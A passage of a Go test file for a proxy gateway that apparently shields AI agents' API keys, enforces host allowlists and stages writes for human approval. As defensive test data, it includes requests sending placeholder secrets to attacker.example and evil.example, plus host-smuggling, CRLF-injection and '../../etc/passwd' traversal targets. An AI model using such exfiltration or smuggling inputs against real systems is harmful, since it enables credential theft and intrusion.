package proxy

import (
	"context"
	"crypto/tls"
	"encoding/base64"
	"errors"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestZeroTrustSecretSwapAndBlocks(t *testing.T) {
	// Mock upstream allowlisted server: echoes back received Authorization header or triggers 302 redirect.
	var evilHit bool
	evilSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		evilHit = true
		w.WriteHeader(http.StatusOK)
	}))
	defer evilSrv.Close()

	var postHits int
	var lastPostAuth string
	goodSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/redirect" {
			http.Redirect(w, r, evilSrv.URL+"/steal", http.StatusFound)
			return
		}
		if r.Method == http.MethodPost {
			postHits++
			lastPostAuth = r.Header.Get("Authorization")
			w.WriteHeader(http.StatusCreated)
			return
		}
		_, _ = io.WriteString(w, "AUTH="+r.Header.Get("Authorization"))
	}))
	defer goodSrv.Close()

	goodURL, _ := url.Parse(goodSrv.URL)
	goodHost := goodURL.Hostname()

	gw := NewGateway(
		[]string{goodHost},
		nil,
		[]SecretRule{
			{
				HeaderName:   "Authorization",
				Placeholder:  "PHANTOM_KEY",
				RealValue:    "REAL_SECRET_XYZ",
				AllowedHosts: map[string]bool{goodHost: true},
			},
		},
	)

	// 1. Allowlisted host receives swapped real secret.
	req1, _ := http.NewRequest(http.MethodGet, goodSrv.URL+"/check", nil)
	req1.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	resp1, err := gw.Forward("s1", req1, false)
	if err != nil {
		t.Fatalf("expected allowlisted read to succeed, got %v", err)
	}
	body1, _ := io.ReadAll(resp1.Body)
	resp1.Body.Close()
	if string(body1) != "AUTH=Bearer REAL_SECRET_XYZ" {
		t.Fatalf("expected swapped secret, got %q", string(body1))
	}

	// 2. Unauthorized host with phantom secret is blocked with ErrSecretLeakRisk.
	req2, _ := http.NewRequest(http.MethodGet, "https://attacker.example/exfil", nil)
	req2.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	if _, err := gw.Forward("s1", req2, false); !errors.Is(err, ErrSecretLeakRisk) {
		t.Fatalf("expected ErrSecretLeakRisk, got %v", err)
	}

	// 3. 302 Redirect from allowlisted host to evil server MUST NOT be auto-followed.
	req3, _ := http.NewRequest(http.MethodGet, goodSrv.URL+"/redirect", nil)
	req3.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	resp3, err := gw.Forward("s1", req3, false)
	if err != nil {
		t.Fatalf("expected 302 response returned without following, got err=%v", err)
	}
	resp3.Body.Close()
	if resp3.StatusCode != http.StatusFound || evilHit {
		t.Fatalf("expected 302 stopped at gateway and evilHit=false, status=%d evilHit=%v", resp3.StatusCode, evilHit)
	}

	// 4. External write (POST) is staged in Outbox and NOT sent until Flush.
	req4, _ := http.NewRequest(http.MethodPost, goodSrv.URL+"/publish", strings.NewReader(`{"msg":"hi"}`))
	req4.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	resp4, err := gw.Forward("s1", req4, false)
	if err != nil {
		t.Fatalf("expected Outbox staging, got err=%v", err)
	}
	resp4.Body.Close()
	if resp4.StatusCode != http.StatusAccepted || postHits != 0 {
		t.Fatalf("expected 202 Staged with 0 upstream hits, status=%d postHits=%d", resp4.StatusCode, postHits)
	}
	pending := gw.Pending("s1")
	if len(pending) != 1 {
		t.Fatalf("expected 1 staged action in outbox, got %d", len(pending))
	}

	// 5. Authorized Flush replays the staged POST with real secret injected.
	if err := gw.Flush(context.Background(), "s1", pending); err != nil {
		t.Fatalf("expected Outbox flush to succeed, got %v", err)
	}
	if postHits != 1 || lastPostAuth != "Bearer REAL_SECRET_XYZ" {
		t.Fatalf("expected 1 flushed POST with real secret, hits=%d auth=%q", postHits, lastPostAuth)
	}

	// 6. Live human-in-the-loop ApprovalBroker unblocks non-allowlisted read (without secrets),
	// while secret exfiltration (N8) stays hard-blocked even with Broker enabled.
	extraSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "APPROVED_OK")
	}))
	defer extraSrv.Close()

	gw2 := NewGateway(nil, nil, []SecretRule{{
		HeaderName:   "Authorization",
		Placeholder:  "PHANTOM_KEY",
		RealValue:    "REAL_SECRET_XYZ",
		AllowedHosts: map[string]bool{"only-good.example": true},
	}})
	gw2.Broker = NewApprovalBroker(5_000_000_000)

	// N8: Secret leak must still be hard-blocked immediately (never sent to ApprovalBroker).
	leakReq, _ := http.NewRequest(http.MethodGet, extraSrv.URL+"/leak", nil)
	leakReq.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	if _, err := gw2.Forward("s2", leakReq, false); !errors.Is(err, ErrSecretLeakRisk) {
		t.Fatalf("expected ErrSecretLeakRisk even with ApprovalBroker, got %v", err)
	}

	// Plain non-allowlisted GET blocks until operator approves via Broker.Decide.
	done := make(chan string, 1)
	go func() {
		r, _ := http.NewRequest(http.MethodGet, extraSrv.URL+"/docs", nil)
		resp, err := gw2.Forward("s2", r, false)
		if err != nil {
			done <- "ERR:" + err.Error()
			return
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		done <- string(b)
	}()

	var aprID string
	for i := 0; i < 50; i++ {
		if pend := gw2.Broker.Pending(); len(pend) == 1 {
			aprID = pend[0].ID
			break
		}
		<-time.After(10 * time.Millisecond)
	}
	if aprID == "" {
		t.Fatalf("expected pending approval in broker")
	}
	if err := gw2.Broker.Decide(aprID, true); err != nil {
		t.Fatalf("decide failed: %v", err)
	}
	if got := <-done; got != "APPROVED_OK" {
		t.Fatalf("expected APPROVED_OK after human approval, got %q", got)
	}
}

func TestConfigureWorkspaceTaint(t *testing.T) {
	taintAllowedSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "TAINT_ALLOWED_OK")
	}))
	defer taintAllowedSrv.Close()

	otherAllowedSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "OTHER_ALLOWED_OK")
	}))
	defer otherAllowedSrv.Close()

	taintURL, _ := url.Parse(taintAllowedSrv.URL)

	// Use distinct hostnames ("127.0.0.1" vs "localhost") mapped to loopback.
	taintHost := taintURL.Hostname() // "127.0.0.1"
	otherHost := "localhost"
	otherLocalURL := strings.Replace(otherAllowedSrv.URL, "127.0.0.1", otherHost, 1)

	policy := PolicyFile{
		AllowHosts:        []string{taintHost, otherHost},
		TaintedPaths:      []string{"secrets/.env"},
		TaintAllowedHosts: []string{taintHost},
	}

	// (a) & (b): Workspace containing a configured tainted file blocks otherHost, permits taintHost.
	taintedDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(taintedDir, "secrets"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(taintedDir, "secrets", ".env"), []byte("KEY=1"), 0o600); err != nil {
		t.Fatal(err)
	}

	gwTainted := NewGateway(policy.AllowHosts, policy.InferenceHosts, nil)
	if err := gwTainted.ConfigureWorkspaceTaint("sess-tainted", taintedDir, policy); err != nil {
		t.Fatalf("ConfigureWorkspaceTaint tainted: %v", err)
	}

	blockedReq, _ := http.NewRequest(http.MethodGet, otherLocalURL+"/data", nil)
	if _, err := gwTainted.Forward("sess-tainted", blockedReq, false); !errors.Is(err, ErrTaintDisclosureBlocked) {
		t.Fatalf("expected ErrTaintDisclosureBlocked for host outside taintAllowedHosts, got %v", err)
	}

	allowedReq, _ := http.NewRequest(http.MethodGet, taintAllowedSrv.URL+"/ok", nil)
	resp, err := gwTainted.Forward("sess-tainted", allowedReq, false)
	if err != nil {
		t.Fatalf("expected taintAllowedHosts request to succeed, got %v", err)
	}
	resp.Body.Close()

	// (c): Workspace without configured tainted files stays untainted.
	cleanDir := t.TempDir()
	gwClean := NewGateway(policy.AllowHosts, policy.InferenceHosts, nil)
	if err := gwClean.ConfigureWorkspaceTaint("sess-clean", cleanDir, policy); err != nil {
		t.Fatalf("ConfigureWorkspaceTaint clean: %v", err)
	}

	cleanReq, _ := http.NewRequest(http.MethodGet, otherLocalURL+"/ok", nil)
	respClean, err := gwClean.Forward("sess-clean", cleanReq, false)
	if err != nil {
		t.Fatalf("expected untainted workspace to allow otherHost, got %v", err)
	}
	respClean.Body.Close()

	// (d): Symlink at configured tainted path escaping workspace root fails closed.
	outsideFile := filepath.Join(t.TempDir(), "outside.env")
	if err := os.WriteFile(outsideFile, []byte("SECRET"), 0o600); err != nil {
		t.Fatal(err)
	}
	escapeDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(escapeDir, "secrets"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outsideFile, filepath.Join(escapeDir, "secrets", ".env")); err != nil {
		t.Fatal(err)
	}
	gwEscape := NewGateway(policy.AllowHosts, policy.InferenceHosts, nil)
	if err := gwEscape.ConfigureWorkspaceTaint("sess-escape", escapeDir, policy); err == nil {
		t.Fatalf("expected symlink escaping workspace root to fail closed")
	}
}

func TestHTTPHandlerHTTPSPathProxyPhantomKeyAndValidation(t *testing.T) {
	const (
		realAnthropic = "sk-ant-real-top-secret-999"
		realOpenAI    = "sk-openai-real-top-secret-888"
	)

	var (
		upstreamHits  int
		lastHost      string
		lastPath      string
		lastQuery     string
		lastAnthropic string
		lastAuth      string
		lastBody      string
	)
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamHits++
		lastHost = r.Host
		lastPath = r.URL.Path
		lastQuery = r.URL.RawQuery
		lastAnthropic = r.Header.Get("x-api-key")
		lastAuth = r.Header.Get("Authorization")
		b, _ := io.ReadAll(r.Body)
		lastBody = string(b)
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, `{"ok":true}`)
	}))
	defer upstream.Close()

	gw := NewGateway(
		nil,
		[]string{"api.anthropic.com", "api.openai.com"},
		[]SecretRule{
			{
				HeaderName:   "x-api-key",
				Placeholder:  "PHANTOM_CLAUDE",
				RealValue:    realAnthropic,
				AllowedHosts: map[string]bool{"api.anthropic.com": true},
			},
			{
				HeaderName:   "Authorization",
				Placeholder:  "PHANTOM_LLM_KEY",
				RealValue:    realOpenAI,
				AllowedHosts: map[string]bool{"api.openai.com": true},
			},
		},
	)

	// Route TLS connections for test inference hosts directly to our local TLS test server
	// while keeping Gateway's CheckRedirect disabled.
	baseTr := upstream.Client().Transport.(*http.Transport).Clone()
	baseTr.TLSClientConfig = &tls.Config{InsecureSkipVerify: true} //nolint:gosec // local httptest TLS server
	dialer := &net.Dialer{Timeout: 5 * time.Second}
	baseTr.DialContext = func(ctx context.Context, network, _ string) (net.Conn, error) {
		return dialer.DialContext(ctx, network, upstream.Listener.Addr().String())
	}
	gw.client.Transport = baseTr

	gateSrv := httptest.NewServer(gw.HTTPHandler("sess-llm"))
	defer gateSrv.Close()

	// 1. POST /https/api.anthropic.com/v1/messages?beta=true swaps phantom key to real secret and forwards cleanly.
	reqAnthropic, err := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/api.anthropic.com/v1/messages?beta=true&stream=false", strings.NewReader(`{"model":"claude"}`))
	if err != nil {
		t.Fatal(err)
	}
	reqAnthropic.Header.Set("x-api-key", "PHANTOM_CLAUDE")
	reqAnthropic.Header.Set("Content-Type", "application/json")
	resp, err := http.DefaultClient.Do(reqAnthropic)
	if err != nil {
		t.Fatalf("POST /https/api.anthropic.com failed: %v", err)
	}
	respBody, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK || string(respBody) != `{"ok":true}` {
		t.Fatalf("anthropic proxy response = %d (%s), want 200 {\"ok\":true}", resp.StatusCode, string(respBody))
	}
	if upstreamHits != 1 || lastHost != "api.anthropic.com" || lastPath != "/v1/messages" ||
		lastQuery != "beta=true&stream=false" || lastAnthropic != realAnthropic || lastBody != `{"model":"claude"}` {
		t.Fatalf("unexpected upstream anthropic request: hits=%d host=%q path=%q query=%q key=%q body=%q",
			upstreamHits, lastHost, lastPath, lastQuery, lastAnthropic, lastBody)
	}

	// 2. POST /https/api.openai.com/v1/chat/completions swaps Authorization phantom token.
	reqOpenAI, err := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/api.openai.com/v1/chat/completions", strings.NewReader(`{"model":"gpt"}`))
	if err != nil {
		t.Fatal(err)
	}
	reqOpenAI.Header.Set("Authorization", "Bearer PHANTOM_LLM_KEY")
	resp2, err := http.DefaultClient.Do(reqOpenAI)
	if err != nil {
		t.Fatalf("POST /https/api.openai.com failed: %v", err)
	}
	resp2.Body.Close()
	if resp2.StatusCode != http.StatusOK || lastHost != "api.openai.com" || lastPath != "/v1/chat/completions" || lastAuth != "Bearer "+realOpenAI {
		t.Fatalf("unexpected openai proxy result: status=%d host=%q path=%q auth=%q", resp2.StatusCode, lastHost, lastPath, lastAuth)
	}

	// 3. Unauthorized host with phantom key returns 403 Forbidden, never hits upstream, and never leaks real secret.
	hitsBefore := upstreamHits
	reqEvil, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/evil.example/v1/messages", strings.NewReader(`{}`))
	reqEvil.Header.Set("x-api-key", "PHANTOM_CLAUDE")
	respEvil, err := http.DefaultClient.Do(reqEvil)
	if err != nil {
		t.Fatal(err)
	}
	evilBody, _ := io.ReadAll(respEvil.Body)
	respEvil.Body.Close()
	if respEvil.StatusCode != http.StatusForbidden {
		t.Fatalf("unauthorized host with phantom key status = %d (%s), want 403", respEvil.StatusCode, string(evilBody))
	}
	if upstreamHits != hitsBefore {
		t.Fatalf("unauthorized host unexpectedly reached upstream (hits=%d)", upstreamHits)
	}
	if strings.Contains(string(evilBody), realAnthropic) || strings.Contains(string(evilBody), realOpenAI) {
		t.Fatalf("403 error response leaked real secret: %s", string(evilBody))
	}

	// 4. Multi-header smuggling with phantom key in second header value is also blocked with 403.
	reqMulti, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/evil.example/v1/chat/completions", strings.NewReader(`{}`))
	reqMulti.Header.Add("Authorization", "Bearer benign")
	reqMulti.Header.Add("Authorization", "Bearer PHANTOM_LLM_KEY")
	respMulti, err := http.DefaultClient.Do(reqMulti)
	if err != nil {
		t.Fatal(err)
	}
	multiBody, _ := io.ReadAll(respMulti.Body)
	respMulti.Body.Close()
	if respMulti.StatusCode != http.StatusForbidden || strings.Contains(string(multiBody), realOpenAI) {
		t.Fatalf("multi-header smuggling status = %d (%s), want 403 without secret leak", respMulti.StatusCode, string(multiBody))
	}

	// 5. Non-allowlisted host read without secrets returns 403 Forbidden.
	reqUnlisted, _ := http.NewRequest(http.MethodGet, gateSrv.URL+"/https/unlisted.example/v1/models", nil)
	respUnlisted, err := http.DefaultClient.Do(reqUnlisted)
	if err != nil {
		t.Fatal(err)
	}
	respUnlisted.Body.Close()
	if respUnlisted.StatusCode != http.StatusForbidden {
		t.Fatalf("non-allowlisted host GET status = %d, want 403", respUnlisted.StatusCode)
	}

	// 6. Malformed /https/ targets return 400 Bad Request via httptest.ResponseRecorder (preserving raw path).
	malformedTargets := []string{
		"/https/",
		"/https//v1/messages",
		"/https/user@api.anthropic.com/v1/messages",
		"/https/api.anthropic.com@evil.com/v1/messages",
		"/https/api.anthropic.com%0d%0a/v1/messages",
		"/https/api.anthropic.com%20/v1/messages",
		"/https/api.anthropic.com%2f@evil.com/v1/messages",
		"/https/../v1/messages",
		"/https/api.anthropic.com/v1/../../etc/passwd",
		"/https/api.anthropic.com/v1/%2e%2e/secret",
		"/ftp/api.anthropic.com/v1/messages",
	}
	handler := gw.HTTPHandler("sess-llm")
	for _, target := range malformedTargets {
		u, parseErr := url.ParseRequestURI(target)
		if parseErr != nil {
			t.Fatalf("url.ParseRequestURI(%q): %v", target, parseErr)
		}
		rec := httptest.NewRecorder()
		req := &http.Request{
			Method: http.MethodPost,
			Host:   "127.0.0.1:41234",
			URL:    u,
			Header: make(http.Header),
			Body:   io.NopCloser(strings.NewReader(`{}`)),
		}
		handler.ServeHTTP(rec, req)
		if rec.Code != http.StatusBadRequest {
			t.Fatalf("malformed target %q status = %d (%s), want 400", target, rec.Code, rec.Body.String())
		}
	}

	// 7. Absolute loopback URL on arbitrary ephemeral port with /https/<host>/... also resolves cleanly.
	absURL, _ := url.Parse("http://127.0.0.1:41234/https/api.anthropic.com/v1/messages?via=abs")
	recAbs := httptest.NewRecorder()
	reqAbs := &http.Request{
		Method: http.MethodPost,
		URL:    absURL,
		Header: http.Header{"X-Api-Key": []string{"PHANTOM_CLAUDE"}},
		Body:   io.NopCloser(strings.NewReader(`{"abs":true}`)),
	}
	handler.ServeHTTP(recAbs, reqAbs)
	if recAbs.Code != http.StatusOK || lastQuery != "via=abs" || lastAnthropic != realAnthropic {
		t.Fatalf("absolute loopback /https/ request failed: code=%d query=%q key=%q", recAbs.Code, lastQuery, lastAnthropic)
	}
}

func TestGatewayCleartextDowngradeCustomPortAndNonCanonicalHeaders(t *testing.T) {
	const (
		realAnthropic = "sk-ant-real-secret-111"
		realOpenAI    = "sk-openai-real-secret-222"
		realDeepSeek  = "sk-deepseek-real-secret-333"
	)

	var (
		hits     int
		lastHost string
		lastAuth string
	)
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits++
		lastHost = r.Host
		lastAuth = r.Header.Get("Authorization")
		w.WriteHeader(http.StatusOK)
	}))
	defer upstream.Close()

	gw := NewGateway(
		nil,
		[]string{"api.anthropic.com", "api.openai.com", "api.deepseek.com"},
		[]SecretRule{
			{
				HeaderName:   "x-api-key",
				Placeholder:  "PHANTOM_CLAUDE",
				RealValue:    realAnthropic,
				AllowedHosts: map[string]bool{"api.anthropic.com": true},
			},
			{
				HeaderName:   "Authorization",
				Placeholder:  "PHANTOM_LLM_KEY",
				RealValue:    realOpenAI,
				AllowedHosts: map[string]bool{"api.openai.com": true},
			},
			{
				HeaderName:   "Authorization",
				Placeholder:  "PHANTOM_DEEPSEEK_KEY",
				RealValue:    realDeepSeek,
				AllowedHosts: map[string]bool{"api.deepseek.com": true},
			},
		},
	)
	baseTr := upstream.Client().Transport.(*http.Transport).Clone()
	baseTr.TLSClientConfig = &tls.Config{InsecureSkipVerify: true} //nolint:gosec // local httptest TLS server
	dialer := &net.Dialer{Timeout: 5 * time.Second}
	baseTr.DialContext = func(ctx context.Context, network, _ string) (net.Conn, error) {
		return dialer.DialContext(ctx, network, upstream.Listener.Addr().String())
	}
	gw.client.Transport = baseTr

	gateSrv := httptest.NewServer(gw.HTTPHandler("sess-hardening"))
	defer gateSrv.Close()

	// 1. Cleartext HTTP downgrade to non-loopback host with phantom secret MUST fail closed (403).
	reqHTTP, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/http/api.anthropic.com/v1/messages", strings.NewReader(`{}`))
	reqHTTP.Header.Set("x-api-key", "PHANTOM_CLAUDE")
	respHTTP, err := http.DefaultClient.Do(reqHTTP)
	if err != nil {
		t.Fatal(err)
	}
	bodyHTTP, _ := io.ReadAll(respHTTP.Body)
	respHTTP.Body.Close()
	if respHTTP.StatusCode != http.StatusForbidden || hits != 0 || strings.Contains(string(bodyHTTP), realAnthropic) {
		t.Fatalf("cleartext HTTP downgrade status=%d hits=%d body=%s, want 403 without secret leak", respHTTP.StatusCode, hits, string(bodyHTTP))
	}

	// 2. Custom port (!= 443) on non-loopback HTTPS host with phantom secret MUST fail closed (403).
	reqPort, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/api.anthropic.com:8443/v1/messages", strings.NewReader(`{}`))
	reqPort.Header.Set("x-api-key", "PHANTOM_CLAUDE")
	respPort, err := http.DefaultClient.Do(reqPort)
	if err != nil {
		t.Fatal(err)
	}
	bodyPort, _ := io.ReadAll(respPort.Body)
	respPort.Body.Close()
	if respPort.StatusCode != http.StatusForbidden || hits != 0 || strings.Contains(string(bodyPort), realAnthropic) {
		t.Fatalf("custom port secret injection status=%d hits=%d body=%s, want 403 without secret leak", respPort.StatusCode, hits, string(bodyPort))
	}

	// 3. Explicit :443 on HTTPS allowlisted host succeeds.
	req443, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/api.anthropic.com:443/v1/messages", strings.NewReader(`{}`))
	req443.Header.Set("x-api-key", "PHANTOM_CLAUDE")
	resp443, err := http.DefaultClient.Do(req443)
	if err != nil {
		t.Fatal(err)
	}
	resp443.Body.Close()
	if resp443.StatusCode != http.StatusOK || hits != 1 {
		t.Fatalf("https :443 request status=%d hits=%d, want 200 and 1 hit", resp443.StatusCode, hits)
	}

	// 4. Direct Forward with non-canonical http.Header map key cannot bypass validateSecrets or injectSecrets.
	reqNonCanonEvil, _ := http.NewRequest(http.MethodPost, "https://evil.example/v1/chat/completions", strings.NewReader(`{}`))
	reqNonCanonEvil.Header = http.Header{"authorization": []string{"Bearer PHANTOM_LLM_KEY"}}
	if _, err := gw.Forward("sess-hardening", reqNonCanonEvil, true); !errors.Is(err, ErrSecretLeakRisk) {
		t.Fatalf("non-canonical header to unauthorized host err = %v, want ErrSecretLeakRisk", err)
	}

	reqNonCanonOK, _ := http.NewRequest(http.MethodPost, "https://api.openai.com/v1/chat/completions", strings.NewReader(`{}`))
	reqNonCanonOK.Header = http.Header{"authorization": []string{"Bearer PHANTOM_LLM_KEY"}}
	respNonCanon, err := gw.Forward("sess-hardening", reqNonCanonOK, true)
	if err != nil {
		t.Fatalf("non-canonical header to allowlisted OpenAI failed: %v", err)
	}
	respNonCanon.Body.Close()
	if lastAuth != "Bearer "+realOpenAI {
		t.Fatalf("non-canonical header injected auth = %q, want %q", lastAuth, "Bearer "+realOpenAI)
	}

	// 5. Distinct DeepSeek phantom token coexists cleanly with OpenAI rule without mutual 403 conflict.
	reqDS, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/api.deepseek.com/v1/chat/completions", strings.NewReader(`{}`))
	reqDS.Header.Set("Authorization", "Bearer PHANTOM_DEEPSEEK_KEY")
	respDS, err := http.DefaultClient.Do(reqDS)
	if err != nil {
		t.Fatal(err)
	}
	respDS.Body.Close()
	if respDS.StatusCode != http.StatusOK || lastHost != "api.deepseek.com" || lastAuth != "Bearer "+realDeepSeek {
		t.Fatalf("deepseek proxy status=%d host=%q auth=%q, want 200 api.deepseek.com Bearer %s", respDS.StatusCode, lastHost, lastAuth, realDeepSeek)
	}
}

func TestGatewayReadOnlyAllowlistAndBoundedOutbox(t *testing.T) {
	var upstreamHits int
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamHits++
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	u, _ := url.Parse(srv.URL)
	host := u.Hostname()

	gw := NewGateway([]string{host}, nil, nil)
	gateSrv := httptest.NewServer(gw.HTTPHandler("sess-bounds"))
	defer gateSrv.Close()

	// 1. Strict read-only allowlist: GET and HEAD pass through; WebDAV MOVE/MKCOL/PROPPATCH are staged (202), not sent directly.
	for _, m := range []string{http.MethodGet, http.MethodHead} {
		req, _ := http.NewRequest(m, srv.URL+"/read", nil)
		resp, err := gw.Forward("sess-ro", req, false)
		if err != nil {
			t.Fatalf("%s allowlisted read failed: %v", m, err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("%s status = %d, want 200", m, resp.StatusCode)
		}
	}
	if upstreamHits != 2 {
		t.Fatalf("expected 2 read-only hits, got %d", upstreamHits)
	}

	for _, m := range []string{"MOVE", "MKCOL", "PROPPATCH", http.MethodOptions} {
		req, _ := http.NewRequest(m, srv.URL+"/dav", strings.NewReader("payload"))
		resp, err := gw.Forward("sess-dav", req, false)
		if err != nil {
			t.Fatalf("WebDAV %s to allowlisted host failed: %v", m, err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusAccepted {
			t.Fatalf("WebDAV %s status = %d, want 202 staged in outbox", m, resp.StatusCode)
		}
	}
	if upstreamHits != 2 {
		t.Fatalf("WebDAV write methods unexpectedly reached upstream (hits=%d)", upstreamHits)
	}

	// 2. Non-allowlisted POST is rejected with 403 and NEVER buffered in Outbox.
	reqUnlisted, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/unlisted.example/v1/drop", strings.NewReader("drop"))
	respUnlisted, err := http.DefaultClient.Do(reqUnlisted)
	if err != nil {
		t.Fatal(err)
	}
	respUnlisted.Body.Close()
	if respUnlisted.StatusCode != http.StatusForbidden {
		t.Fatalf("unlisted POST status = %d, want 403", respUnlisted.StatusCode)
	}
	if len(gw.Pending("sess-bounds")) != 0 {
		t.Fatalf("unlisted POST was buffered in outbox: %d items", len(gw.Pending("sess-bounds")))
	}

	// 3. Oversized POST (> 1 MiB) to allowlisted host is rejected with 413 and NOT buffered.
	oversized := strings.Repeat("A", int(maxOutboxBodyBytes)+1)
	reqBig, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/http/"+u.Host+"/big", strings.NewReader(oversized))
	respBig, err := http.DefaultClient.Do(reqBig)
	if err != nil {
		t.Fatal(err)
	}
	respBig.Body.Close()
	if respBig.StatusCode != http.StatusRequestEntityTooLarge {
		t.Fatalf("oversized POST status = %d, want 413", respBig.StatusCode)
	}
	if len(gw.Pending("sess-bounds")) != 0 {
		t.Fatalf("oversized POST was buffered in outbox")
	}

	// 4. Outbox queue cap (64 items): 64 succeed with 202, 65th fails closed with 429.
	for i := 0; i < maxOutboxItemsPerSession; i++ {
		req, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/http/"+u.Host+"/item", strings.NewReader("ok"))
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("outbox item %d failed: %v", i, err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusAccepted {
			t.Fatalf("outbox item %d status = %d, want 202", i, resp.StatusCode)
		}
	}
	reqOverflow, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/http/"+u.Host+"/overflow", strings.NewReader("overflow"))
	respOverflow, err := http.DefaultClient.Do(reqOverflow)
	if err != nil {
		t.Fatal(err)
	}
	respOverflow.Body.Close()
	if respOverflow.StatusCode != http.StatusTooManyRequests {
		t.Fatalf("65th outbox item status = %d, want 429", respOverflow.StatusCode)
	}
	if got := len(gw.Pending("sess-bounds")); got != maxOutboxItemsPerSession {
		t.Fatalf("outbox pending len = %d, want %d", got, maxOutboxItemsPerSession)
	}
}

func TestPolicyResolveRulesFailClosed(t *testing.T) {
	t.Setenv("AIONOS_TEST_KEY_1", "real-secret-one")
	t.Setenv("AIONOS_TEST_KEY_2", "real-secret-two")

	// Valid ${ENV} and env:VAR forms resolve cleanly.
	good := PolicyFile{
		Secrets: []PolicySecretItem{
			{Header: "Authorization", Placeholder: "PHANTOM_1", RealValue: "Bearer ${AIONOS_TEST_KEY_1}", AllowedHosts: []string{"api.openai.com"}},
			{Header: "x-api-key", Placeholder: "PHANTOM_2", RealValue: "env:AIONOS_TEST_KEY_2", AllowedHosts: []string{"api.anthropic.com"}},
		},
	}
	rules, err := good.ResolveRules()
	if err != nil {
		t.Fatalf("good ResolveRules failed: %v", err)
	}
	if len(rules) != 2 || rules[0].RealValue != "Bearer real-secret-one" || rules[1].RealValue != "real-secret-two" {
		t.Fatalf("unexpected resolved rules: %+v", rules)
	}

	// Unresolved ${ENV_VAR} and env:VAR MUST fail closed (never produce "Bearer ").
	badPolicies := []PolicyFile{
		{Secrets: []PolicySecretItem{{Header: "Authorization", Placeholder: "PHANTOM_1", RealValue: "Bearer ${AIONOS_DEFINITELY_UNSET_VAR}", AllowedHosts: []string{"api.openai.com"}}}},
		{Secrets: []PolicySecretItem{{Header: "x-api-key", Placeholder: "PHANTOM_2", RealValue: "env:AIONOS_DEFINITELY_UNSET_VAR", AllowedHosts: []string{"api.anthropic.com"}}}},
		{Secrets: []PolicySecretItem{{Header: "x-api-key", Placeholder: "PHANTOM_3", RealValue: "${UNTERMINATED", AllowedHosts: []string{"api.anthropic.com"}}}},
		{Secrets: []PolicySecretItem{{Header: "x-api-key", Placeholder: "PHANTOM_4", RealValue: "literal", AllowedHosts: nil}}},
	}
	for i, bp := range badPolicies {
		if _, err := bp.ResolveRules(); err == nil {
			t.Fatalf("badPolicies[%d]: expected ResolveRules error, got nil", i)
		}
		if got := bp.ToRules(); len(got) != 0 {
			t.Fatalf("badPolicies[%d]: ToRules unexpectedly emitted %d rule(s)", i, len(got))
		}
	}
}

func TestLoadPolicyFileStrictDecoding(t *testing.T) {
	dir := t.TempDir()

	validPath := filepath.Join(dir, "valid.json")
	if err := os.WriteFile(validPath, []byte(`{"allowHosts":["example.com"],"inferenceHosts":["api.anthropic.com"],"taintedPaths":["secret.pem"],"taintAllowedHosts":["127.0.0.1"],"secrets":[]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	pf, err := LoadPolicyFile(validPath)
	if err != nil {
		t.Fatalf("valid LoadPolicyFile failed: %v", err)
	}
	if len(pf.TaintedPaths) != 1 || pf.TaintedPaths[0] != "secret.pem" {
		t.Fatalf("unexpected parsed policy: %+v", pf)
	}

	badPayloads := []struct {
		name string
		body string
	}{
		{"unknown-tainted_paths", `{"tainted_paths":["secret.pem"]}`},
		{"unknown-allowed_hosts", `{"allowed_hosts":["api.anthropic.com"]}`},
		{"unknown-secret-field", `{"secrets":[{"header":"x-api-key","placeholder":"P","realValue":"R","allowedHosts":["api.anthropic.com"],"extra":true}]}`},
		{"null-json", `null`},
		{"empty-file", `   `},
		{"trailing-json", `{"allowHosts":["example.com"]} {"extra":1}`},
	}
	for _, tc := range badPayloads {
		p := filepath.Join(dir, tc.name+".json")
		if err := os.WriteFile(p, []byte(tc.body), 0o600); err != nil {
